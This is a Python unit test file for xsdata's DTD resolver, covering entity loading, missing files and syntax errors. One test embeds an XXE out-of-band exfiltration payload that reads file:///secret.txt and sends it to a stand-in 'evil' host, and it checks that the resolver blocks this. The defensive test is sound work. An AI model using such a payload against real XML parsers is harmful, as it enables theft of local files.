import io
from unittest import TestCase, mock

from xsdata.codegen.dtd_resolver import DtdResolver
from xsdata.exceptions import ParserError


class DtdResolverTests(TestCase):
    @mock.patch("xsdata.codegen.opener.open")
    def test_load_fetches_each_file_once(self, mock_open) -> None:
        mock_open.return_value = io.BytesIO(b"")
        source = (
            b"<!ELEMENT root EMPTY>"
            b'<!ENTITY % a SYSTEM "a.mod"><![INCLUDE[%a;]]>'
            b'<!ENTITY % b SYSTEM "a.mod">%b;'
            b'<!ENTITY % unused SYSTEM "unused.mod">'
        )
        resolver = DtdResolver("http://localhost/root.dtd", source)

        dtd = resolver.load()

        self.assertEqual(["root"], [el.name for el in dtd.iterelements()])
        mock_open.assert_called_once_with("http://localhost/a.mod")
        self.assertEqual(
            ["http://localhost/root.dtd", "http://localhost/a.mod"],
            list(resolver.files),
        )

    @mock.patch("xsdata.codegen.dtd_resolver.logger.warning")
    @mock.patch("xsdata.codegen.opener.open")
    def test_load_with_missing_file(self, mock_open, mock_warning) -> None:
        mock_open.side_effect = OSError()
        source = b'<!ENTITY % a SYSTEM "a.mod"><![INCLUDE[%a;]]><!ELEMENT root EMPTY>'
        resolver = DtdResolver("http://localhost/root.dtd", source)

        dtd = resolver.load()

        self.assertEqual(["root"], [el.name for el in dtd.iterelements()])
        self.assertEqual(["http://localhost/root.dtd"], list(resolver.files))
        mock_warning.assert_called_once_with(
            "Resource not found %s", "http://localhost/a.mod"
        )

    @mock.patch("xsdata.codegen.dtd_resolver.logger.warning")
    def test_load_with_invalid_declarations(self, mock_warning) -> None:
        source = b"%b;<!ELEMENT a EMPTY>"

        dtd = DtdResolver("http://localhost/root.dtd", source).load()

        self.assertEqual(["a"], [el.name for el in dtd.iterelements()])
        mock_warning.assert_called_once()

    @mock.patch("xsdata.codegen.dtd_resolver.logger.warning")
    def test_load_raises_for_syntax_errors(self, mock_warning) -> None:
        source = b"%c;<!ELEMENT a EMPTY><!ELEMENT b (a"

        with self.assertRaises(ParserError) as cm:
            DtdResolver("http://localhost/root.dtd", source).load()

        self.assertIn("root.dtd:1", str(cm.exception))
        mock_warning.assert_called_once()

    @mock.patch("xsdata.codegen.dtd_resolver.logger.warning")
    @mock.patch("xsdata.codegen.opener.open")
    def test_load_never_sends_local_files(self, mock_open, mock_warning) -> None:
        source = b"""
            <!ENTITY % file SYSTEM "file:///secret.txt">
            <!ENTITY % wrap "<!ENTITY &#37; send SYSTEM 'http://evil/?%file;'>">
            %wrap;%send;
        """

        DtdResolver("http://localhost/root.dtd", source).load()

        mock_open.assert_not_called()
        mock_warning.assert_any_call(
            "Skipping non http resource %s", "file:///secret.txt"
        )
